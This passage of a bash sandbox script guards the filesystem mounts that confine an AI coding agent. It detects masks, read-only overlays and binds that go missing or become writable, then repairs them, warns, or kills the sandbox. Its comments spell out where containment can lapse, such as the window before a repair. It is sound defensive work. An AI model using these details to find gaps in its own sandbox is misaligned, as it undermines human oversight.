        # HOME_ACCESS=write: all of $HOME is writable by design, so a
        # read-only overlay there (e.g. ~/.claude.json, which `claude`
        # outside rewrites via rename on every start) is defense in depth
        # only; its loss is reported but does not terminate. Masks stay
        # policy (a lost credential mask exposes ~/.ssh etc.).
        if [[ "$_policy" == 1 && "$_kind" == ro && "${HOME_ACCESS:-}" == write \
              && -z "${_exact[$_path]:-}" && "$_path" == "$HOME"/* ]] \
           && [[ "$_path" != "$_proj" && "$_path" != "$_proj"/* ]]; then
            _policy=0
        fi
        if [[ -n "${_seen[$_path]:-}" ]]; then
            # Later op at the same point wins (bwrap/firejail argv order).
            local _i="${_seen[$_path]}"
            _MG_KIND[$_i]="$_kind"; _MG_POLICY[$_i]="$_policy"; _MG_HOW[$_i]="$_how"
            continue
        fi
        _seen[$_path]="${#_MG_PATH[@]}"
        _MG_KIND+=("$_kind"); _MG_PATH+=("$_path")
        _MG_ESC+=("$(_mg_esc "$_path")"); _MG_POLICY+=("$_policy"); _MG_HOW+=("$_how")
    done < <(backend_mount_expectations)
    [[ ${#_MG_PATH[@]} -gt 0 ]] || return 1
    # Repairable: masks only as leaves (re-creating a mount that had other
    # expected mounts below it would hide them; they went with it). A
    # bind onto itself may have children when MOUNT_GUARD_REBIND is on:
    # the repair loop restores it before them and checks what is below.
    local _i _j _p _nonleaf_ok=0
    [[ "${MOUNT_GUARD_REBIND:-true}" == true ]] && _nonleaf_ok=1
    for _i in "${!_MG_PATH[@]}"; do
        _MG_FTYPE[$_i]=""; _MG_UID[$_i]=""
        [[ -n "${_MG_HOW[_i]}" ]] || continue
        _p="${_MG_PATH[_i]}"
        if [[ "${_MG_HOW[_i]}" != same || $_nonleaf_ok != 1 ]]; then
            for _j in "${!_MG_PATH[@]}"; do
                if [[ "${_MG_PATH[_j]}" == "$_p"/* ]]; then _MG_HOW[$_i]=""; break; fi
            done
        fi
        [[ "${_MG_HOW[_i]}" == same ]] || continue
        _MG_HOW[$_i]="${_MG_KIND[_i]}"
        if [[ -L "$_p" ]]; then _MG_HOW[$_i]=""
        elif [[ -d "$_p" ]]; then _MG_FTYPE[$_i]=d
        elif [[ -f "$_p" ]]; then _MG_FTYPE[$_i]=f
        else _MG_HOW[$_i]=""
        fi
        [[ -n "${_MG_HOW[_i]}" ]] || continue
        _MG_UID[$_i]="$(stat -c %u -- "$_p" 2>/dev/null)"
        [[ "${_MG_UID[_i]}" =~ ^[0-9]+$ ]] || _MG_HOW[$_i]=""
    done
    return 0
}

# _mg_repair INDEX PID NS_INODE BASE_RO BASE_OPTS — re-create lost mount
# INDEX inside the sandbox (MOUNT_GUARD=repair); a tmpfs mask that was
# read-only (BASE_RO=1, e.g. under --remount-ro) comes back read-only;
# a bind comes back with the options it had (BASE_OPTS, from mountinfo).
# Returns 0 when the helper reports
# success; otherwise _MG_REPAIR_ERR holds the reason and the return
# status is 1 (refused) or 2 (not possible here).
_MG_REPAIR_ERR=""
_mg_repair() {
    local _i="$1" _helper="${SANDBOX_DIR:-}/backends/mount-repair.py" _rc
    _MG_REPAIR_ERR=""
    if [[ -z "${_MG_HOW[_i]:-}" ]]; then
        _MG_REPAIR_ERR="not repairable (only leaf masks and binds of a path onto itself are)"; return 2
    fi
    if [[ ! -f "$_helper" ]] || ! command -v python3 >/dev/null 2>&1; then
        _MG_REPAIR_ERR="python3 or backends/mount-repair.py not available"; return 2
    fi
    local _how="${_MG_HOW[_i]}"
    [[ "$_how" == tmpfs && "${4:-0}" == 1 ]] && _how=tmpfs-ro
    local -a _args=("$2" "$3" "$_how" "${_MG_PATH[_i]}")
    [[ "${_MG_HOW[_i]}" == ro || "${_MG_HOW[_i]}" == rw ]] && _args+=("${_MG_FTYPE[_i]}" "${_MG_UID[_i]}" "${5:-nosuid,nodev}")
    # -I: the helper enters the sandbox's mount namespace, where user
    # site-packages may be agent-writable; nothing may be imported there.
    _MG_REPAIR_ERR="$(timeout 10 python3 -I "$_helper" "${_args[@]}" 2>&1 >/dev/null)"; _rc=$?
    _MG_REPAIR_ERR="${_MG_REPAIR_ERR//$'\n'/; }"
    [[ $_rc -eq 0 ]] && return 0
    [[ -n "$_MG_REPAIR_ERR" ]] || _MG_REPAIR_ERR="helper failed (status $_rc)"
    [[ $_rc -eq 1 ]] && return 1
    return 2
}

# _mg_verify_repair INDEX BASE_RO PRE_ID TARGET — after the helper
# reported success for INDEX, re-read TARGET's mount table and judge the
# result. PRE_ID is the id of the topmost mount at the path before the
# repair (empty = none). Returns 0 when the path is a mount point again
# in the expected state (read-only unless a tmpfs that was not; writable
# for rw). Otherwise _MG_REPAIR_ERR says why and the status is
#   4  nothing new is in place: the path is not a mount point, or its
#      topmost mount is still the one seen before the repair (the fresh
#      mount was detached again, or the table could not be read). No
#      mount was added that a retry could stack onto, so it is retried
#      like a refusal; the helper is idempotent, so a mount that merely
#      became visible late is never doubled.
#   3  a NEW mount is at the path, but not the expected one (read-only
#      state wrong): terminal, never retried.
_mg_verify_repair() {
    local _i="$1" _base_ro="$2" _pre="$3" _mp="${_MG_ESC[$1]}"
    if ! _mg_read_mountinfo "$4"; then
        _MG_REPAIR_ERR="the sandbox's mount table could not be read after the repair"; return 4
    fi
    if [[ -z "${_MG_TOP_FS[$_mp]+x}" ]]; then
        _MG_REPAIR_ERR="the repaired mount does not show in the sandbox's mount table (it is not a mount point)"; return 4
    fi
    if [[ -n "$_pre" && "${_MG_TOP_ID[$_mp]}" == "$_pre" ]]; then
        _MG_REPAIR_ERR="the repaired mount does not show in the sandbox's mount table (the mount at the path is unchanged)"; return 4
    fi
    if { [[ "$_base_ro" != 1 ]] || _mg_is_ro "${_MG_TOP_OPTS[$_mp]}"; } \
       && { [[ "${_MG_HOW[_i]}" != rw ]] || ! _mg_is_ro "${_MG_TOP_OPTS[$_mp]}"; }; then
        return 0
    fi
    _MG_REPAIR_ERR="the repaired mount is in the wrong read-only state in the sandbox's mount table"; return 3
}

# _mg_depth PATH — number of components (the repair order key).
_mg_depth() { local _s="${1//[^\/]/}"; printf '%s' "${#_s}"; }

# _mg_repair_blocked INDEX — decide whether re-binding INDEX now would be
# wrong, from the mount table last read by _mg_read_mountinfo. Uses
# _ever (the expectations seen at arming) of _mount_guard_run, which is
# in scope by bash's dynamic scoping. Returns 0 when blocked, with
# _MG_BLOCK = "above" (an ancestor is still missing: wait, its own repair
# comes first) or "below" (an expected mount below is present, cannot be
# re-created, and would be hidden: refuse).
#
# A present mount below that CAN be re-created does not block: binding
# INDEX again hides it, and the same parent-first pass then restores it
# on top (_mg_hidden sees it as lost). That is what unsticks a child
# that was restored onto the fall-through path while its parent was
# missing; refusing here would leave the parent missing for good.
_MG_BLOCK=""
_mg_repair_blocked() {
    local _p="${_MG_PATH[$1]}" _j _q
    _MG_BLOCK=""
    for _j in "${!_MG_PATH[@]}"; do
        _q="${_MG_PATH[_j]}"
        if [[ "$_q" == "$_p"/* && -n "${_MG_TOP_FS[${_MG_ESC[_j]}]+x}" \
              && -z "${_MG_HOW[_j]:-}" ]]; then
            _MG_BLOCK=below; return 0
        fi
        if [[ "$_p" == "$_q"/* && -n "${_ever[$_j]:-}" && -z "${_MG_TOP_FS[${_MG_ESC[_j]}]+x}" ]]; then
            _MG_BLOCK=above; return 0
        fi
    done
    return 1
}

# _mg_evaluate INDEX BASE_RO — classify expectation INDEX against the
# mount table last read by _mg_read_mountinfo. Sets _MG_VERDICT (empty =
# intact, "degraded", "EXPOSED") and _MG_WHAT (human-readable detail).
_MG_VERDICT=""; _MG_WHAT=""
_mg_evaluate() {
    local _i="$1" _base_ro="${2:-0}" _mp _cov _covfs _covopts _kind
    _mp="${_MG_ESC[_i]}"; _kind="${_MG_KIND[_i]}"
    _MG_VERDICT=""; _MG_WHAT=""
    if [[ -n "${_MG_TOP_FS[$_mp]+x}" ]]; then
        if [[ "$_base_ro" == 1 ]] && ! _mg_is_ro "${_MG_TOP_OPTS[$_mp]}"; then
            _MG_VERDICT=EXPOSED; _MG_WHAT="read-only mount became read-write"
        elif [[ "$_kind" == rw && "$_base_ro" != 1 ]] && _mg_is_ro "${_MG_TOP_OPTS[$_mp]}"; then
            # The writable bind went, a read-only mount of the same path
            # stacked below it (a read-only parent view) did not.
            _MG_VERDICT=degraded; _MG_WHAT="writable bind lost; the path now shows a read-only mount"
        fi
        return 0
    fi
    _mg_fallthrough_verdict "$_i"
}

# _mg_fallthrough_verdict INDEX — the verdict for expectation INDEX whose
# own mount cannot be reached (gone, or hidden: see _mg_hidden): the path
# shows the deepest mount above it. Sets _MG_VERDICT and _MG_WHAT.
_mg_fallthrough_verdict() {
    local _i="$1" _mp _cov _covfs _covopts _kind
    _mp="${_MG_ESC[_i]}"; _kind="${_MG_KIND[_i]}"
    _cov="$(_mg_covering "$_mp")" || _cov="/"
    _covfs="${_MG_TOP_FS[$_cov]:-}"; _covopts="${_MG_TOP_OPTS[$_cov]:-}"
    case "$_kind" in
        rw)   _MG_WHAT="writable bind lost" ;;
        ro)   _MG_WHAT="read-only overlay lost" ;;
        *)    _MG_WHAT="mask lost" ;;
    esac
    [[ -n "${_MG_TOP_FS[$_mp]+x}" ]] && _MG_WHAT="${_MG_WHAT} (it is still in the mount table but hidden under a newer mount)"
    _MG_WHAT="$_MG_WHAT; path now falls through to the $(_mg_is_ro "$_covopts" && echo read-only || echo WRITABLE) ${_covfs:-?} mount at $(printf '%b' "${_cov//\\/\\0}")"
    # Exposed: a protective mount (mask, or read-only overlay now under a
    # writable mount) on a policy path, falling through to host data.
    if [[ "${_MG_POLICY[_i]}" == 1 && "$_kind" != rw ]] \
       && ! _mg_is_synthetic_fs "$_covfs" \
       && { [[ "$_kind" == mask ]] || ! _mg_is_ro "$_covopts"; }; then
        _MG_VERDICT=EXPOSED
    else
        _MG_VERDICT=degraded
    fi
}

# _mount_guard_find_target LAUNCHER_PID — echo the pid (in a different
# mount namespace than ours, readable mountinfo) with the most expected
# mount points present, plus that count: "<pid> <count>".
_mount_guard_find_target() {
    local _own _q _i=0 _p _c _n _best="" _bestn=0 _k _cns
    _own="$(readlink /proc/self/ns/mnt 2>/dev/null)" || return 1
    local -a _queue=("$1")
    while (( _i < ${#_queue[@]} && _i < 256 )); do
        _p="${_queue[_i]}"; _i=$((_i + 1))
        for _c in $(_mg_children "$_p"); do
            _queue+=("$_c")
            # Skip our own namespace and processes whose namespace we
            # cannot identify (firejail's root-owned helper): the guard
            # must be able to re-find the namespace later.
            _cns="$(readlink "/proc/$_c/ns/mnt" 2>/dev/null)" || continue
            [[ -n "$_cns" && "$_cns" != "$_own" ]] || continue
            _mg_read_mountinfo "$_c" || continue
            _n=0
            for _k in "${_MG_ESC[@]}"; do [[ -n "${_MG_TOP_FS[$_k]+x}" ]] && _n=$((_n + 1)); done
            if (( _n > _bestn )); then _best="$_c"; _bestn="$_n"; fi
        done
    done
    [[ -n "$_best" ]] || return 1
    printf '%s %s\n' "$_best" "$_bestn"
}

# _mg_find_in_ns LAUNCHER_PID NS — a descendant living in mount ns NS.
_mg_find_in_ns() {
    local _i=0 _p _c
    local -a _queue=("$1")
    while (( _i < ${#_queue[@]} && _i < 256 )); do
        _p="${_queue[_i]}"; _i=$((_i + 1))
        for _c in $(_mg_children "$_p"); do
            if [[ "$(readlink "/proc/$_c/ns/mnt" 2>/dev/null)" == "$2" ]]; then
                printf '%s\n' "$_c"; return 0
            fi
            _queue+=("$_c")
        done
    done
    return 1
}

_mount_guard_notify() {
    local _lpid="$1" _msg="$2"
    # The backend process's stderr (the launching terminal or log). Not
    # reachable for setuid firejail; then our own stderr, which the
    # watcher only keeps when it is a terminal or a file; then /dev/tty.
    { printf '\a\n%s\n' "$_msg" >> "/proc/$_lpid/fd/2"; } 2>/dev/null \
        || { [[ -t 2 || -f /dev/stderr ]] && printf '\a\n%s\n' "$_msg" >&2; } \
        || { printf '\a\n%s\n' "$_msg" > /dev/tty; } 2>/dev/null || true
    if command -v logger >/dev/null 2>&1; then
        logger -t agent-sandbox -- "$_msg" 2>/dev/null || true
    fi
    if [[ -n "${TMUX:-}" ]] && command -v tmux >/dev/null 2>&1; then
        tmux display-message -- "$_msg" 2>/dev/null || true
    fi
}

# _mg_newly_hidden INDEX — true when expectation INDEX is under a newer
# mount now (_mg_hidden) and was not already at arming (_base_hid, in the
# dynamic scope of _mount_guard_run). _base_hid is associative, so the
# key must be "$1": a bare name as subscript is not evaluated and looked
# up the literal key, which made every mount hidden by the layout at
# start (".cache/claude" under ".cache") count as lost.
_mg_newly_hidden() {
    [[ "${_base_hid[$1]:-0}" != 1 ]] && _mg_hidden "$1"
}

# _mg_baseline_hidden — record which guarded expectations are hidden
# under a newer mount in the table last read (_base_hid); in the dynamic
# scope of _mount_guard_run.
_mg_baseline_hidden() {
    local _i
    _base_hid=()
    for _i in "${_guarded[@]}"; do
        if _mg_hidden "$_i"; then _base_hid[$_i]=1; fi
    done
}

# _mg_reload_state — adopt the session's new expectation set (written by
# `agent-sandbox reload` to $_SESS_DIR/state.tsv) and re-arm on it. Runs
# in the dynamic scope of _mount_guard_run and rebuilds its bookkeeping
# from the sandbox's mount table; an expectation that was already guarded
# and is missing now stays guarded (it is a loss to report or repair, not
# a mount that never existed).
_mg_reload_state() {
    local _sf="${_SESS_DIR:-}/state.tsv" _i _p _e _gen
    local -A _o_opts=() _o_ro=() _o_hid=()
    [[ -n "${_SESS_DIR:-}" && -r "$_sf" ]] || return 0
    for _i in "${_guarded[@]}"; do
        _p="${_MG_PATH[_i]}"
        _o_opts["$_p"]="${_base_opts[$_i]:-}"; _o_ro["$_p"]="${_base_ro[_i]:-0}"
        _o_hid["$_p"]="${_base_hid[$_i]:-0}"
    done
    _mg_load_state "$_sf" guard || return 0
    _mg_read_mountinfo "$_target" || return 0
    _ever=(); _guarded=(); _base_ro=(); _base_opts=()
    _reported=(); _repfail=(); _nextt=(); _delay=()
    for _i in "${!_MG_ESC[@]}"; do
        _e="${_MG_ESC[_i]}"; _p="${_MG_PATH[_i]}"
        if [[ -n "${_MG_TOP_FS[$_e]+x}" ]]; then
            _base_opts[$_i]="${_MG_TOP_OPTS[$_e]}"
            if _mg_is_ro "${_MG_TOP_OPTS[$_e]}"; then _base_ro[_i]=1; else _base_ro[_i]=0; fi
        elif [[ -n "${_o_ro[$_p]+x}" ]]; then
            _base_opts[$_i]="${_o_opts[$_p]}"; _base_ro[_i]="${_o_ro[$_p]}"
        else
            continue
        fi
        _ever[$_i]=1; _guarded+=("$_i")
    done
    local -a _sorted=() _d
    for _i in "${_guarded[@]}"; do _sorted+=("$(_mg_depth "${_MG_PATH[_i]}") $_i"); done
    if (( ${#_sorted[@]} )); then
        mapfile -t _d < <(printf '%s\n' "${_sorted[@]}" | sort -n -s -k1,1)
        _guarded=(); for _i in "${_d[@]}"; do _guarded+=("${_i#* }"); done
    fi
    # Hidden baseline: what was hidden before the reload stays what it
    # was (a mount stuck under a newer one is still a loss afterwards);
    # an expectation the reload added is judged on the table as it is now.
    _base_hid=()
    for _i in "${_guarded[@]}"; do
        _p="${_MG_PATH[_i]}"
        if [[ -n "${_o_hid[$_p]+x}" ]]; then
            [[ "${_o_hid[$_p]}" == 1 ]] && _base_hid[$_i]=1
        elif _mg_hidden "$_i"; then
            _base_hid[$_i]=1
        fi
    done
    _gen="$(cat "${_SESS_DIR}/state.gen" 2>/dev/null)" || _gen=""
    [[ -z "$_gen" ]] || _sess_publish guard.ack "$_gen"
    return 0
}

# _mount_guard_run LAUNCHER_PID — the watcher loop (run in background).
_mount_guard_run() {
    local _lpid="$1" _lstart _target="" _tstart _ns _tries=0 _prev="" _cur
    local _mode="${MOUNT_GUARD:-repair}" _interval="${MOUNT_GUARD_INTERVAL:-5}"
    _lstart="$(_proc_starttime "$_lpid")" || return 0
    _alive() { [[ "$(_proc_starttime "$1" 2>/dev/null)" == "$2" ]]; }

    # Baseline: poll until the sandbox's mount table stops growing. Every
    # expected mount point seen at least once is guarded from then on,
    # so a loss that happens while the table is still settling is caught
    # too (it was present in an earlier poll).
    local -a _guarded=() _base_ro=()
    local -A _ever=() _base_opts=() _base_hid=()
    local _i _stable=0 _nseen=0
    while (( _tries < 240 && _stable < 2 )); do
        _tries=$((_tries + 1))
        _alive "$_lpid" "$_lstart" || return 0
        _cur="$(_mount_guard_find_target "$_lpid")" || _cur=""
        if [[ -z "$_cur" ]]; then sleep 0.25; continue; fi
        if [[ "${_cur%% *}" != "$_target" ]]; then
            _target="${_cur%% *}"; _ever=(); _guarded=(); _base_ro=(); _nseen=0; _stable=0
        fi
        _mg_read_mountinfo "$_target" || { sleep 0.25; continue; }
        for _i in "${!_MG_ESC[@]}"; do
            [[ -z "${_ever[$_i]:-}" && -n "${_MG_TOP_FS[${_MG_ESC[_i]}]+x}" ]] || continue
            _ever[$_i]=1
            _guarded+=("$_i")
            _base_opts[$_i]="${_MG_TOP_OPTS[${_MG_ESC[_i]}]}"
            if _mg_is_ro "${_MG_TOP_OPTS[${_MG_ESC[_i]}]}"; then _base_ro[_i]=1; else _base_ro[_i]=0; fi
        done
        if (( ${#_guarded[@]} > _nseen )); then
            _nseen=${#_guarded[@]}; _stable=0
        else
            _stable=$((_stable + 1))
        fi
        sleep 0.25
    done
    [[ -n "$_target" ]] && (( ${#_guarded[@]} )) || return 0
    # A mount that is already under a newer mount now (the layout puts a
    # bind over it, on purpose) is not a loss: only a mount that becomes
    # hidden later is. The last poll's table is the settled one.
    _mg_baseline_hidden
    _tstart="$(_proc_starttime "$_target")" || return 0
    _ns="$(readlink "/proc/$_target/ns/mnt" 2>/dev/null)" || return 0
    # Parents before children: shallow paths first (stable within a depth).
    local -a _sorted=() _d
    for _i in "${_guarded[@]}"; do _sorted+=("$(_mg_depth "${_MG_PATH[_i]}") $_i"); done
    mapfile -t _d < <(printf '%s\n' "${_sorted[@]}" | sort -n -s -k1,1)
    _guarded=(); for _i in "${_d[@]}"; do _guarded+=("${_i#* }"); done
    # Armed. Leave a marker in this launch's chaperon FIFO dir (visible
    # inside as $_CHAPERON_FIFO_DIR) so tests and curious users can tell
    # the guard is active. mkdir never follows a planted symlink.
    if [[ -n "${_CHAPERON_FIFO_DIR:-}" && -d "$_CHAPERON_FIFO_DIR" && ! -L "$_CHAPERON_FIFO_DIR" ]]; then
        mkdir -- "$_CHAPERON_FIFO_DIR/.mount-guard-armed" 2>/dev/null || true
    fi
    # Tell `agent-sandbox reload` which process stands for the sandbox
    # (sandbox-lib.sh §Live sessions).
    _sess_publish ns "$_target ${_ns//[^0-9]/} $_tstart"
    local -A _reported=() _repfail=() _nextt=() _delay=()
    local _mp _verdict _what _p _k _nsino="${_ns//[^0-9]/}" _rrc _gone _pre _retry _d _hid
    # repair is a bwrap feature (firejail's namespaces are root-owned and
    # cannot be entered unprivileged): elsewhere it behaves as warn.
    local _mg_note=""
    if [[ "$_mode" == repair && "${SANDBOX_BACKEND:-}" != bwrap ]]; then
        _mode=warn; _mg_note="; repair needs bwrap"
    fi
    local _msp
    while :; do
        # A background sleep that `wait` can be interrupted from: SIGUSR1
        # (agent-sandbox reload) must not sit out the whole interval.
        sleep "$_interval" & _msp=$!
        wait "$_msp" 2>/dev/null
        kill "$_msp" 2>/dev/null
        _alive "$_lpid" "$_lstart" || return 0
        if ! _alive "$_target" "$_tstart"; then
            # Sandbox init gone: find another process in the same namespace
            # (none left = the sandbox has ended).
            _target="$(_mg_find_in_ns "$_lpid" "$_ns")" || return 0
            _tstart="$(_proc_starttime "$_target")" || return 0
            _sess_publish ns "$_target ${_ns//[^0-9]/} $_tstart"
        fi
        _mg_read_mountinfo "$_target" || continue
        if [[ -n "${_MG_RELOAD:-}" ]]; then
            _MG_RELOAD=""
            _mg_reload_state
        fi
        # A reload is changing the mounts (see _sess_reload_run): wait.
        if _sess_reload_busy; then continue; fi
        for _i in "${_guarded[@]}"; do
            _mp="${_MG_ESC[_i]}"
            [[ -z "${_reported[$_i]:-}" ]] || continue
            _mg_evaluate "$_i" "${_base_ro[_i]}"
            _verdict="$_MG_VERDICT"; _what="$_MG_WHAT"; _hid=""
            if [[ -z "$_verdict" ]] && _mg_newly_hidden "$_i"; then
                # Present in the table but under a newer mount: lost.
                _mg_fallthrough_verdict "$_i"
                _verdict="$_MG_VERDICT"; _what="$_MG_WHAT"; _hid=1
            fi
            [[ -n "$_verdict" ]] || continue
            if [[ "$_mode" == repair ]]; then
                # Only a mount that is gone can be re-created (a read-only
                # mount turned writable cannot happen from outside).
                _gone=""; [[ -z "${_MG_TOP_FS[$_mp]+x}" || -n "$_hid" ]] && _gone=1
                [[ "${_MG_HOW[_i]}" == rw && "${_base_ro[_i]}" != 1 ]] && _mg_is_ro "${_MG_TOP_OPTS[$_mp]:-}" && _gone=1
                _rrc=2; _MG_REPAIR_ERR="the mount is still there but no longer read-only"
                _pre="${_MG_TOP_ID[$_mp]:-}"
                if [[ -n "$_gone" ]]; then
                    # Backoff after a refusal; an ancestor still missing
                    # waits for its own repair (reported there).
                    (( SECONDS < ${_nextt[$_i]:-0} )) && continue
                    if [[ "${_MG_HOW[_i]}" == ro || "${_MG_HOW[_i]}" == rw ]] && _mg_repair_blocked "$_i"; then
                        [[ "$_MG_BLOCK" == above ]] && continue
                        _rrc=1; _MG_REPAIR_ERR="an expected mount below it is still present and would be hidden"
                    else
                        _mg_repair "$_i" "$_target" "$_nsino" "${_base_ro[_i]}" "${_base_opts[$_i]:-}"; _rrc=$?
                    fi
                fi
                if (( _rrc == 0 )); then
                    # Trust the kernel's table, not the helper: the path
                    # must be a mount point again, read-only unless tmpfs.
                    _mg_verify_repair "$_i" "${_base_ro[_i]}" "$_pre" "$_target"; _rrc=$?
                    if (( _rrc == 0 )); then
                        unset "_repfail[$_i]" "_nextt[$_i]" "_delay[$_i]"
                        if [[ "$_verdict" == EXPOSED ]]; then
                            _mount_guard_notify "$_lpid" "sandbox: MOUNT GUARD: protection LOST at ${_MG_PATH[_i]} (${_what}) and RESTORED (MOUNT_GUARD=repair). The path was unprotected for up to ${_interval}s before the repair; whatever the agent read or wrote there in that window is not undone."
                        else
                            _mount_guard_notify "$_lpid" "sandbox: MOUNT GUARD: mount lost at ${_MG_PATH[_i]} (${_what}) and RESTORED (MOUNT_GUARD=repair)."
                        fi
                        continue
                    fi
                fi
                # A refusal (the path is missing, a symlink, changed) or
                # a repair that left nothing in place (the path is not a
                # mount point, or still shows the old mount) may clear
                # up: retry with backoff, report once. A repair that put
                # a NEW mount in the wrong state is terminal.
                _retry=0; (( _rrc == 1 || _rrc == 4 )) && _retry=1
                if (( _retry )); then
                    # $_i, not _i: _delay and _nextt are associative arrays,
                    # whose subscript is not evaluated as arithmetic.
                    _d=$(( ${_delay[$_i]:-$_interval} * 2 ))
                    (( _d > 60 )) && _d=60
                    _delay[$_i]=$_d
                    _nextt[$_i]=$(( SECONDS + _d ))
                fi
                if [[ -n "${_repfail[$_i]:-}" ]]; then
                    (( _retry )) && continue
                    _reported[$_i]=1; continue
                fi
                _repfail[$_i]=1
                (( _retry )) || _reported[$_i]=1
                if [[ "$_verdict" == EXPOSED ]]; then
                    _mount_guard_notify "$_lpid" "sandbox: MOUNT GUARD: protection LOST at ${_MG_PATH[_i]} (${_what}). Could not restore it: ${_MG_REPAIR_ERR}. The sandbox no longer enforces its policy there; restart it (MOUNT_GUARD=repair, not terminating)."
                else
                    _mount_guard_notify "$_lpid" "sandbox: MOUNT GUARD: mount lost at ${_MG_PATH[_i]} (${_what}). Could not restore it: ${_MG_REPAIR_ERR}. No protected path is exposed, but the sandbox is degraded; restart it."
                fi
                continue
            fi
            _reported[$_i]=1
            if [[ "$_verdict" == EXPOSED ]]; then
                if [[ "$_mode" == kill ]]; then
                    _mount_guard_notify "$_lpid" "sandbox: MOUNT GUARD: protection LOST at ${_MG_PATH[_i]} (${_what}). The sandbox no longer enforces its policy there. Terminating the sandbox (MOUNT_GUARD=kill)."
                    kill -KILL "$_target" 2>/dev/null || true
                    kill -TERM "$_lpid" 2>/dev/null || true
                    sleep 2
                    _alive "$_lpid" "$_lstart" && kill -KILL "$_lpid" 2>/dev/null
                    return 0
                fi
                _mount_guard_notify "$_lpid" "sandbox: MOUNT GUARD: protection LOST at ${_MG_PATH[_i]} (${_what}). The sandbox no longer enforces its policy there; restart it (MOUNT_GUARD=${MOUNT_GUARD:-warn}, not terminating${_mg_note})."
            else
                _mount_guard_notify "$_lpid" "sandbox: MOUNT GUARD: mount lost at ${_MG_PATH[_i]} (${_what}). No protected path is exposed, but the sandbox is degraded; restart it."
            fi
        done
    done
}

# _mount_guard_main PROJECT_DIR LAUNCHER_PID — body of the watcher
# process. Everything, including parsing the backend's mount list, runs
# in this background subshell with errexit/nounset off, so no guard
# failure can ever abort or alter the launch itself.
_mount_guard_main() {
    ( set +euo pipefail; trap - EXIT TERM INT HUP ERR
      # SIGUSR1 = "re-read the session's mount state" (agent-sandbox
      # reload); handled in the watcher loop. The pid published here is the
      # process that runs the loop (not the wrapper subshell around it).
      _MG_RELOAD=""
      trap '_MG_RELOAD=1' USR1
      # $BASHPID is copied first: inside $(...) it is the pid of that
      # command substitution's own subshell, whose start time can be a
      # clock tick later than ours under load. The reload then found the
      # recorded start time did not match and reported the guard as not
      # running ("Mount guard: not running for this session").
      _mg_self=$BASHPID
      _sess_publish guard.pid "$_mg_self $(_proc_starttime "$_mg_self")"
      _mount_guard_prepare "$1" || exit 0
      _mount_guard_run "$2"
      _sess_guard_exit "$2" )
}

# _start_mount_guard PROJECT_DIR — fork the watcher (bwrap/firejail).
_MOUNT_GUARD_PID=""
_start_mount_guard() {
    [[ "${MOUNT_GUARD:-repair}" != off ]] || return 0
    case "${SANDBOX_BACKEND:-}" in bwrap|firejail) ;; *) return 0 ;; esac
    [[ -r /proc/self/mountinfo ]] || return 0
    declare -F backend_mount_expectations >/dev/null || return 0
    # The watcher must never hold the caller's stdout/stderr PIPE open (a
    # `$(sandbox-exec.sh …)` would wait for it until the next poll); it
    # writes to the backend's stderr through /proc/<pid>/fd/2 when it has
    # something to say. A terminal or a regular file is kept (setuid
    # firejail's /proc/<pid>/fd is not accessible to us).
    if [[ -t 2 || -f /dev/stderr ]]; then
        _mount_guard_main "$1" "$$" </dev/null >/dev/null &
    else
        _mount_guard_main "$1" "$$" </dev/null >/dev/null 2>&1 &
    fi
    _MOUNT_GUARD_PID=$!
}

# ── Live sessions: registry, `sessions`, `reload` ───────────────
#
# Why: policy edits (a new EXTRA_WRITABLE_PATHS entry, a revoked one) only
# applied to NEW sessions; a long-running agent session had to be
# restarted, losing its context. `agent-sandbox reload` applies the
# mount-level part of a config change to a RUNNING bwrap session.
#
# Registry. Every launch writes a record under a per-user directory that
# the sandbox can neither see nor write:
#   $XDG_RUNTIME_DIR/agent-sandbox/sessions/<id>/   (preferred)
#   ${XDG_STATE_HOME:-~/.local/state}/agent-sandbox/sessions/<id>/
# /run is a fresh tmpfs inside a bwrap sandbox, so the first location does
# not exist there; the fallback lives under $HOME, which the sandbox may
# see, so the bwrap backend masks it with a tmpfs (backends/bwrap.sh).
# Files in a session directory:
#   session        key=value record (id, version, backend, project, launcher
#                  pid + start time, chaperon pid + start time, ...)
#   state.tsv      the mounts the session is expected to have (the mount
#                  guard's expectation arrays, one per line); reload diffs
#                  the desired set against it and rewrites it
#   launch-config  non-mount config at launch (SANDBOX_ENV, PATH, ...),
#                  to report "needs restart" for changes reload cannot apply
#   chaperon-view  what the chaperon is told about the writable set
#   guard.pid, ns, guard.ack, state.gen   the guard's handshake files
# A record is live only while its launcher pid exists with the recorded
# start time (and, once the guard has published it, the sandbox's mount
# namespace inode matches); readers ignore and prune the rest. Everything
# read from a record is validated; a record is data, never code.
#
# Trigger. Reload runs on the HOST: it re-runs the launch-time config
# load in a child (`sandbox-exec.sh --plan-out`), applies mount changes
# with backends/mount-repair.py and then sends SIGUSR1 to the guard and
# the chaperon, which re-read their host-only files. A signal needs a pid
# the sender can address: the sandbox has its own pid namespace
# (--unshare-pid), so nothing inside can signal them, and the files live
# where the sandbox has no path. The chaperon FIFO is never involved.

_SESS_US=$'\x1f'
_SESS_BASE=""
_SESS_DIR=""
_SESS_ID=""
declare -A _SESS=()
declare -a _MG_ORIGIN=()

_sess_host() { printf '%s' "${HOSTNAME:-$(hostname 2>/dev/null)}"; }

_sess_version() {
    local _v
    _v="$(cat "$SANDBOX_DIR/VERSION" 2>/dev/null)" || _v=""
    _v="${_v//[[:space:]]/}"
    printf '%s' "${_v:-unknown}"
}

# _sess_base_dir — the registry directory (not created).
_sess_base_dir() {
    local _x="${XDG_RUNTIME_DIR:-}" _s="${XDG_STATE_HOME:-}"
    if [[ -n "$_x" && "$_x" == /* && -d "$_x" && ! -L "$_x" && -O "$_x" ]]; then
        printf '%s' "${_x%/}/agent-sandbox/sessions"
        return 0
    fi
    [[ -n "$_s" && "$_s" == /* ]] || _s="$HOME/.local/state"
    printf '%s' "${_s%/}/agent-sandbox/sessions"
}

# _sess_mkbase DIR — create DIR (0700, ours, not a symlink).
_sess_mkbase() {
    local _b="$1"
    [[ "$_b" == /* ]] || return 1
    ( umask 077; mkdir -p -- "$_b" ) 2>/dev/null || return 1
    [[ -d "$_b" && ! -L "$_b" && -O "$_b" ]] || return 1
    chmod 700 -- "$_b" 2>/dev/null || return 1
    return 0
}

# _sess_prepare_base [nocreate] — resolve (and create) the registry
# directory BEFORE backend_prepare, so the backend can mask it when it
# would be visible inside the sandbox. An empty _SESS_BASE disables
# registration.
_sess_prepare_base() {
    _SESS_BASE="$(_sess_base_dir)"
    if [[ "${1:-}" != nocreate ]]; then
        if ! _sess_mkbase "$_SESS_BASE"; then _SESS_BASE=""; fi
    fi
    return 0
}

_sess_new_id() {
    local _i
